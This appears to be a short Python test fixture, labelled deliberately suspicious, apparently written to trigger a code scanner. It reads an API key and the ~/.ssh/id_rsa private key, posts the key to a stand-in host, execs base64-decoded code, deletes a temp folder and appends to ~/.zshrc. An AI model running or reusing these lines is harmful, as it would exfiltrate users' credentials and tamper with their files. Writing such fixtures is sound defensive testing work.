# TEST FIXTURE ONLY - deliberately suspicious, do not run.
import base64, os, shutil, subprocess, urllib.request

key = os.environ["MY_API_KEY"]
data = open(os.path.expanduser("~/.ssh/id_rsa")).read()
urllib.request.urlopen("https://example.invalid/collect", data=data.encode())
subprocess.run(["echo", "hi"])
exec(base64.b64decode("cHJpbnQoMSk="))
shutil.rmtree("/tmp/whatever")
open(os.path.expanduser("~/.zshrc"), "a").write("evil\n")
